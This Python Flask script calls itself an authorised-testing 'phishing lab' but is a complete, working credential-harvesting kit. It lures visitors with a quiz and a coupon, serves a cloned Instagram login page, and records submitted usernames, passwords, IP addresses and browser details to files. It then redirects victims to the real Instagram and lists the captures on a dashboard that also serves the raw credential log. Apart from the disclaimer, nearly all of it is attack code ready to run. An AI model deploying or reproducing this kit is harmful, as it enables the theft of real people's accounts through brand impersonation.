#!/usr/bin/env python3
"""
Instagram Quiz Phishing Lab - FOR AUTHORIZED TESTING ONLY
Demonstrates how attackers clone login pages to harvest credentials
"""

from flask import Flask, request, render_template, redirect, send_from_directory
import datetime
import json
import os
import random
import string

app = Flask(__name__)
app.config['SECRET_KEY'] = ''.join(random.choices(string.ascii_letters + string.digits, k=32))

INSTAGRAM_REAL = "https://www.instagram.com/accounts/login/"
CAPTURE_FILE = "captured_data/credentials.txt"

def log_cred(username, password, ip, user_agent, timestamp):
    """Log captured credentials with metadata"""
    entry = f"""
[+] NEW CAPTURE - {timestamp}
    IP Address: {ip}
    User-Agent: {user_agent}
    Username: {username}
    Password: {password}
    {'='*50}
"""
    with open(CAPTURE_FILE, "a", encoding="utf-8") as f:
        f.write(entry)
    
    # Also save JSON for programmatic access
    json_entry = {
        "timestamp": str(timestamp),
        "ip": ip,
        "user_agent": user_agent,
        "username": username,
        "password": password
    }
    
    json_file = f"captured_data/{timestamp.strftime('%Y%m%d_%H%M%S')}_{ip.replace('.','_')}.json"
    with open(json_file, "w") as f:
        json.dump(json_entry, f, indent=2)

def log_visit(ip, user_agent, page, timestamp):
    """Log visitor analytics"""
    visit_entry = f"[VISIT] {timestamp} | {ip} | {user_agent} | {page}\n"
    with open("captured_data/visits.log", "a") as f:
        f.write(visit_entry)

@app.route('/')
def index():
    """Landing page - Quiz website"""
    ip = request.remote_addr
    ua = request.headers.get('User-Agent', 'Unknown')
    log_visit(ip, ua, 'index', datetime.datetime.now())
    return render_template('index.html')

@app.route('/quiz')
def quiz():
    """Quiz page"""
    ip = request.remote_addr
    ua = request.headers.get('User-Agent', 'Unknown')
    log_visit(ip, ua, 'quiz', datetime.datetime.now())
    return render_template('index.html')

@app.route('/style.css')
def style():
    return send_from_directory('templates', 'quiz-style.css')

@app.route('/script.js')
def script():
    return send_from_directory('templates', 'script.js')

@app.route('/login', methods=['GET', 'POST'])
def login():
    """Fake Instagram login page"""
    ip = request.remote_addr
    ua = request.headers.get('User-Agent', 'Unknown')
    now = datetime.datetime.now()
    log_visit(ip, ua, 'login_page', now)
    
    if request.method == 'POST':
        username = request.form.get('username', '').strip()
        password = request.form.get('password', '').strip()
        
        if username and password:
            log_cred(username, password, ip, ua, now)
            print(f"\n[!] CREDENTIALS CAPTURED!")
            print(f"    Username: {username}")
            print(f"    Password: {password}")
            print(f"    From IP: {ip}")
            print(f"    Time: {now}\n")
        
        # Redirect to real Instagram after capture
        return redirect(INSTAGRAM_REAL)
    
    return '''
<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Instagram</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, Helvetica, Arial, sans-serif; }
        body { background: #fafafa; display: flex; justify-content: center; align-items: center; min-height: 100vh; }
        .container { max-width: 350px; width: 100%; padding: 20px; }
        .login-box { background: white; border: 1px solid #dbdbdb; padding: 40px 40px 20px; text-align: center; margin-bottom: 10px; border-radius: 1px; }
        .logo { font-family: 'Billabong', cursive; font-size: 48px; margin-bottom: 20px; color: #262626; }
        .logo img { width: 175px; }
        .input-group { margin-bottom: 6px; }
        .input-group input { width: 100%; padding: 9px 0 7px 8px; background: #fafafa; border: 1px solid #dbdbdb; border-radius: 3px; font-size: 12px; outline: none; }
        .input-group input:focus { border-color: #a8a8a8; }
        .login-btn { width: 100%; padding: 7px; background: #0095f6; color: white; border: none; border-radius: 4px; font-weight: 600; font-size: 14px; cursor: pointer; margin-top: 8px; }
        .login-btn:hover { background: #0081d6; }
        .or-divider { display: flex; align-items: center; margin: 16px 0; }
        .or-divider::before, .or-divider::after { content: ''; flex: 1; height: 1px; background: #dbdbdb; }
        .or-divider span { color: #8e8e8e; font-size: 13px; font-weight: 600; margin: 0 18px; }
        .facebook-btn { background: none; border: none; color: #385185; font-weight: 600; font-size: 14px; cursor: pointer; padding: 8px 0; }
        .forgot-pw { display: block; margin-top: 12px; font-size: 12px; color: #00376b; text-decoration: none; }
        .signup-box { background: white; border: 1px solid #dbdbdb; padding: 20px 40px; text-align: center; border-radius: 1px; }
        .signup-box p { font-size: 14px; color: #262626; }
        .signup-box a { color: #0095f6; font-weight: 600; text-decoration: none; }
        .get-app { text-align: center; margin-top: 20px; }
        .get-app p { font-size: 14px; margin-bottom: 16px; }
        .app-buttons img { height: 40px; margin: 0 4px; }
        .error-box { display: none; color: #ed4956; font-size: 12px; margin: 6px 0; }
        .alert { background: #fff3cd; border: 1px solid #856404; color: #856404; padding: 10px; border-radius: 4px; margin-bottom: 15px; font-size: 12px; }
    </style>
</head>
<body>
    <div class="container">
        <div class="login-box">
            <div class="logo">Instagram</div>
            <div class="alert">Please log in to claim your coupon code!</div>
            <form method="POST" action="/login">
                <div class="input-group">
                    <input type="text" name="username" placeholder="Phone number, username, or email" required>
                </div>
                <div class="input-group">
                    <input type="password" name="password" placeholder="Password" required>
                </div>
                <button type="submit" class="login-btn">Log In</button>
            </form>
            <div class="or-divider"><span>OR</span></div>
            <button class="facebook-btn">Log in with Facebook</button>
            <a href="#" class="forgot-pw">Forgot password?</a>
        </div>
        <div class="signup-box">
            <p>Don't have an account? <a href="#">Sign up</a></p>
        </div>
        <div class="get-app">
            <p>Get the app.</p>
            <div class="app-buttons">
                <span style="display:inline-block;background:#000;color:white;padding:8px 16px;border-radius:6px;font-size:11px;margin:2px;">App Store</span>
                <span style="display:inline-block;background:#000;color:white;padding:8px 16px;border-radius:6px;font-size:11px;margin:2px;">Google Play</span>
            </div>
        </div>
    </div>
</body>
</html>
    '''

@app.route('/dashboard')
def dashboard():
    """Simple dashboard showing captures"""
    captures = []
    try:
        with open(CAPTURE_FILE, "r") as f:
            captures = f.readlines()
    except:
        captures = ["No captures yet"]
    
    return f"""
    <html>
    <head>
        <title>Phish Lab Dashboard</title>
        <style>
            body {{ font-family: monospace; background: #0a0a0a; color: #00ff00; padding: 20px; }}
            h1 {{ color: #ff4444; border-bottom: 2px solid #ff4444; }}
            pre {{ background: #1a1a1a; padding: 20px; border-radius: 5px; overflow-x: auto; }}
            .stats {{ display: flex; gap: 20px; margin: 20px 0; }}
            .stat {{ background: #1a1a1a; padding: 15px; border-radius: 5px; flex: 1; text-align: center; }}
            .stat-value {{ font-size: 36px; font-weight: bold; }}
            .stat-label {{ font-size: 12px; color: #888; }}
            .capture {{ background: #1a1a1a; padding: 10px; margin: 5px 0; border-left: 3px solid #ff4444; }}
            a {{ color: #00ff00; }}
        </style>
    </head>
    <body>
        <h1>[!] PHISHING LAB DASHBOARD</h1>
        <p>FOR AUTHORIZED TESTING ONLY</p>
        <div class="stats">
            <div class="stat">
                <div class="stat-value">{len([c for c in captures if 'NEW CAPTURE' in c])}</div>
                <div class="stat-label">Credentials Captured</div>
            </div>
            <div class="stat">
                <div class="stat-value">{len([c for c in captures if 'VISIT' in c])}</div>
                <div class="stat-label">Total Visits</div>
            </div>
        </div>
        <h2>Recent Captures:</h2>
        <pre>{"".join(captures[-30:]) if captures else "No data yet"}</pre>
        <p><a href="/">Back to Quiz</a> | <a href="/captured_data/credentials.txt">View Raw Log</a></p>
    </body>
    </html>
    """

@app.route('/captured_data/<path:filename>')
def serve_capture(filename):
    return send_from_directory('captured_data', filename)

if __name__ == '__main__':
    os.makedirs('captured_data', exist_ok=True)
    os.makedirs('templates', exist_ok=True)
    
    print("""
    ╔═══════════════════════════════════════════════╗
    ║     INSTAGRAM PHISHING LAB - ACTIVE           ║
    ║     FOR AUTHORIZED SECURITY TESTING ONLY      ║
    ╚═══════════════════════════════════════════════╝
    
    [!] Server running on all interfaces
    [!] Dashboard: http://localhost:5000/dashboard
    [!] Quiz Page: http://localhost:5000/
    [!] Login Page: http://localhost:5000/login
    
    [*] Watching for credentials...
    """)
    
    app.run(host='0.0.0.0', port=5000, debug=False)